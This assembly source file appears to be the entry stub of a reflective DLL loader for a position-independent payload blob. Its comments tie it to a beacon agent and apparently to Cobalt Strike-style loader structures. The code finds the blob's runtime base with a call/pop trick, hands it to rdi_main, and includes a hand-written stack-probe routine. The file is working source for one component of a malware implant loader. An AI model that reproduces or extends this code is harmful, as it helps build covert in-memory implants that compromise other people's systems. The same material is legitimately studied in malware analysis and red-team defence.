; rdi_entry.asm - stage-0 blob entry stub (x64, nasm -f win64)
;
; The whole payload blob is position independent. _rdi_entry is the blob
; entry (offset 0). It computes the runtime base of the blob with the
; classic call/pop RIP-tag trick and passes it to rdi_main (extern "C"),
; which never returns in practice (DLL_BEACON_START blocks in agent_main).
;
; Build: nasm -f win64 -o rdi_entry.o rdi_entry.asm

default rel

section .text$A
global _rdi_entry
extern rdi_main

_rdi_entry:
    push    rsi
    push    rdi
    push    rbx
    push    rbp
    push    r15
    sub     rsp, 0x28          ; shadow space + alignment
    call    _rip_tag
_rip_tag:
    pop     rbx                ; rbx = runtime base of the blob
    sub     rbx, (_rip_tag - _rdi_entry)
    mov     rcx, rbx           ; arg0 = base
    call    rdi_main
    add     rsp, 0x28
    pop     r15
    pop     rbp
    pop     rbx
    pop     rdi
    pop     rsi
    ret

; ── ___chkstk_ms ────────────────────────────────────────────────────────────
; rdi_main's frame is ~5KB (decrypted header copy + section table + the CS
; ALLOCATED_MEMORY/USER_DATA structs), so clang emits a call to the mingw
; stack-probe routine in its prologue. -nostdlib provides nothing; the DLL
; gets it from mingw's crt, the bootstrap gets it here. Semantics are the
; standard mingw-w64 ___chkstk_ms: RAX = frame size, probe pages downward
; from the caller's RSP so the OS grows the committed stack (guard pages).
global ___chkstk_ms
___chkstk_ms:
    push    rcx
    cmp     rax, 0x1000
    lea     rcx, [rsp + 8]     ; = original RSP (ret addr slot)
    jb      .chk_end
.chk_loop:
    sub     rcx, 0x1000
    test    qword [rcx], rcx   ; touch the page - grows the stack
    sub     rax, 0x1000
    cmp     rax, 0x1000
    ja      .chk_loop
.chk_end:
    sub     rcx, rax
    test    qword [rcx], rcx
    pop     rcx
    ret